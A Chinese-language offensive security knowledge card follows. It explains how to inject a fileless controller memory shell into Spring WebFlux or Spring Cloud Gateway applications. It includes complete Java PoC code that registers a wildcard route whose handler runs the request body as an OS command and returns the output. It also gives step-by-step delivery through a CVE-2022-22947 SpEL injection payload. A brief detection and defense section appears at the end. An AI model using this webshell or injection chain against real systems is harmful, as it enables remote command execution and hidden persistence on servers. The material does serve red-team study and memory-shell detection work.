---
id: web-java-framework-spring-webflux-reactive-controller-memshell
title: Spring WebFlux Controller 内存马：reactive RequestMappingHandlerMapping.registerMapping 动态注册路由
type: scenario
domain: web
path: web/java/framework/spring
technique: webflux-reactive-controller-memshell
aliases:
- WebFlux Controller 内存马
- 响应式 Controller 内存马
- reactive RequestMappingHandlerMapping
- PatternsRequestCondition 内存马
- registerHandlerMethod WebFlux
- Spring Cloud Gateway Controller 内存马
tags:
- spring
- webflux
- spring-cloud-gateway
- memshell
- requestmapping
- dynamic-route
- persistence
- java
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V823
  verified_at: '2026-11-15T17:41:35+08:00'
  notes: 已对照原文全文与 19 张图核对：reactive RequestMappingHandlerMapping.registerMapping(info,handler,method) 与私有 registerHandlerMethod(handler,method,info) 两种注册方式、RequestMappingInfo(new PatternsRequestCondition(PathPatternParser().parse("/*")), new RequestMethodsRequestCondition(), null...) 构造、executeCommand(@RequestBody String)→Runtime.exec→Scanner 回显与原文代码一致；图09 POST / 执行 ls 回显 ShellStr.txt/pom.xml/src/target 验证成功；图10 确认 WebFlux 无 HttpServletRequest/Response（冰蝎适配失败）；图11-15 为 WebFilter 链分析、图16-18 哥斯拉 Header 判定与 JDK8/JDK11 连接、图19 illegal reflective access 告警，均已按既有卡跳过/在卡内引用。未验证点：卡片 PoC 为原文代码的等价精简，未本地编译运行；"纯 Gateway 环境需先确认 RequestMappingHandlerMapping Bean"为审慎表述，原文 Gateway demo 直接可用。dedup：与 MVC AbstractUrlHandlerMapping/registerHandler、MVC registerMapping、WebFilter 链替换卡均非同栈同链，--force 新增成立；dup-scan 无涉及 pair；frontmatter 无 sources/source_url；技术类不适用 affected_versions。
---

## 一句话结论

在 Spring WebFlux（如 Spring Cloud Gateway）应用中，若能执行 Java 代码并拿到响应式 `RequestMappingHandlerMapping` Bean，可用 `new RequestMappingInfo(new PatternsRequestCondition(new PathPatternParser().parse("/*")), new RequestMethodsRequestCondition(), ...)` 配合 `registerMapping(info, handler, method)` 在运行期动态注册一个 Controller；注册后攻击者方法的请求体被直接当作命令执行并回显，形成无文件 Controller 内存马（也可反射调用私有 `registerHandlerMethod`）。

## 原理

- Spring WebFlux 的注解式路由由 `org.springframework.web.reactive.result.method.annotation.RequestMappingHandlerMapping` 维护。`registerMapping(RequestMappingInfo info, Object handler, Method method)` 可以在运行期把任意方法注册为处理器，不要求方法带 `@RequestMapping` 注解。
- 与 Spring MVC 版的区别：这里使用响应式包中的 `org.springframework.web.reactive.result.condition.PatternsRequestCondition`、`org.springframework.web.reactive.result.method.RequestMappingInfo` 与 `org.springframework.web.reactive.result.method.annotation.RequestMappingHandlerMapping`；路径模式仍用 `org.springframework.web.util.pattern.PathPatternParser`（spring-web 共享类）解析。
- 匹配条件构造：`new PatternsRequestCondition(new PathPatternParser().parse("/*"))` 匹配所有路径；`new RequestMethodsRequestCondition()`（空参）不限制 HTTP 方法；`new RequestMappingInfo(patterns, methods, null, null, null, null, null)` 的其余条件为 null。构造器参数个数/顺序随 Spring 版本变化，需要按目标版本调整。
- 危险方法签名：`ResponseEntity executeCommand(@RequestBody String reqBody)`。WebFlux 会把请求体绑定到 String，`Runtime.getRuntime().exec(reqBody)` 执行命令，再用 `new Scanner(process.getInputStream()).useDelimiter("\\A").next()` 读取全部输出，作为 200 响应回显。
- 另一种注册路径：反射调用 `requestMappingHandlerMapping.getClass().getDeclaredMethod("registerHandlerMethod", Object.class, Method.class, RequestMappingInfo.class)`，参数顺序为 `(handler, method, info)`，效果相同。
- 内存马属性：类与路由只存在于 JVM 内存，重启即失效；每个 Controller 对应一个/多个路由，`/*` 这类通配路由可能遮蔽业务路由或命中安全过滤器，容易被溯源，因此实战常更偏好 WebFilter 链替换方案（见关联卡）。
- 投递方式：在 CVE-2022-22947 等 SpEL 注入场景中，用 `ReflectUtils.defineClass(...)` + `MLet` 加载该类的字节码并调用 `doInject(<reactive RequestMappingHandlerMapping>, ...)`；也可在任意已有 Java 代码执行的场景直接加载。

## 触发条件

- 已能在目标 JVM 执行 Java 代码（SpEL/表达式注入、反序列化、脚本引擎等）。
- 目标为 Spring WebFlux / Spring Cloud Gateway，且容器里存在响应式 `RequestMappingHandlerMapping` Bean（WebFlux 注解式配置启用）；纯 Gateway 环境需先确认该 Bean 是否存在，不存在则退回 WebFilter 链替换方案。
- 注册的路由未被安全过滤器/网关前缀拦截；使用 `/*` 时要评估对业务路由的覆盖影响。

## 利用步骤

1. 编写 Controller 内存马类（见 PoC），编译为 class。
2. 用 `org.springframework.util.Base64Utils.encodeToString(classBytes)` 生成字节码 Base64（或通过其他方式把字节码放入内存）。
3. 通过 SpEL/其他入口 `T(org.springframework.cglib.core.ReflectUtils).defineClass('Memshell', <base64>, new javax.management.loading.MLet(new java.net.URL[0], T(java.lang.Thread).currentThread().getContextClassLoader())).doInject(<RequestMappingHandlerMapping>)` 加载并注入。
4. 访问注册的路径，POST 命令字符串（如 `ls`），读取命令输出。
5. 清理：内存马重启失效；需要立即清除时重建 handler mapping 或重启进程。

## PoC

```java
import org.springframework.http.HttpStatus;
import org.springframework.http.ResponseEntity;
import org.springframework.web.bind.annotation.RequestBody;
import org.springframework.web.reactive.result.condition.PatternsRequestCondition;
import org.springframework.web.reactive.result.condition.RequestMethodsRequestCondition;
import org.springframework.web.reactive.result.method.RequestMappingInfo;
import org.springframework.web.reactive.result.method.annotation.RequestMappingHandlerMapping;
import org.springframework.web.util.pattern.PathPatternParser;

import java.io.IOException;
import java.util.Scanner;

public class SpringRequestMappingMemshell {
    public static String doInject(RequestMappingHandlerMapping mapping) {
        try {
            // 方式一：公开 registerMapping
            java.lang.reflect.Method method =
                SpringRequestMappingMemshell.class.getDeclaredMethod("executeCommand", String.class);
            PatternsRequestCondition url =
                new PatternsRequestCondition(new PathPatternParser().parse("/*"));
            RequestMethodsRequestCondition ms = new RequestMethodsRequestCondition();
            RequestMappingInfo info =
                new RequestMappingInfo(url, ms, null, null, null, null, null);
            mapping.registerMapping(info, new SpringRequestMappingMemshell(), method);
            return "inject-success";
        } catch (Exception e) {
            return "inject-error";
        }
    }

    public ResponseEntity<String> executeCommand(@RequestBody String reqBody) throws IOException {
        String out = new Scanner(Runtime.getRuntime().exec(reqBody).getInputStream())
                        .useDelimiter("\\A").next();
        return new ResponseEntity<>(out, HttpStatus.OK);
    }
}
```

方式二（私有 `registerHandlerMethod`，参数顺序 handler/method/info）：`mapping.getClass().getDeclaredMethod("registerHandlerMethod", Object.class, Method.class, RequestMappingInfo.class)`，`setAccessible(true)` 后 `invoke(mapping, new SpringRequestMappingMemshell(), method, info)`。

验证：访问 `/*` 路由并 POST `ls`，响应体返回目录列表即成功（原文在 Spring Cloud Gateway 环境中通过 POST `/` 执行 `ls` 回显 `ShellStr.txt`、`pom.xml`、`src`、`target`）。

## 变体与关联

- 变体：不同 Spring 版本的 `RequestMappingInfo` 构造器参数不同（是否包含 `PathPatternsRequestCondition`、额外条件项），需按版本反射或调整参数。
- 变体：容器中没有响应式 `RequestMappingHandlerMapping` Bean 时，改用 WebFilter 链替换：[[web-java-framework-spring-webflux-filteringwebhandler-memshell]]。
- 关联（MVC 侧同类注册手法）：[[web-java-framework-spring-mvc-pathpattern-memshell]]、[[web-java-framework-spring-abstracthandlermethodmapping-detecthandlermethods-memshell]]、[[web-java-framework-spring-abstracturlhandlermapping-registerhandler-memshell]]。
- 关联（投递链）：[[web-java-expression-spel-spring-cloud-gateway-22947-defineclass-mlet-memshell]]、[[web-java-expression-spel-spring-cloud-gateway-22947-webflux-filtermemshell]]。
- 边界：`/*` 路由会遮蔽业务路由或触发鉴权过滤器；重启即失效；JDK 11+ 上 `defineClass` 会产生 illegal reflective access 告警日志。

## 检测与防御

- 检测：运行期扫描 `RequestMappingHandlerMapping` 的 mappingRegistry，查找非启动期注册、无业务对应源码的 handler；异常通配路由（`/*`、随机短路径）。
- 检测：JDK 11+ 出现 `org.springframework.cglib.core.ReflectUtils`、`ClassLoader.defineClass`、`MLet` 相关 illegal reflective access 告警；WebFlux 应用出现未知 Controller 的 POST 请求。
- 防御：修复 SpEL/表达式注入与 actuator 暴露面；限制运行期动态注册路由的反射调用（SecurityManager/Agent 监控）；内存马排查工具定期比对路由表；重启后复核。
- 响应：重启清理内存马，审计注入入口（如 CVE-2022-22947 路由 API），检查同类 filter 型内存马。
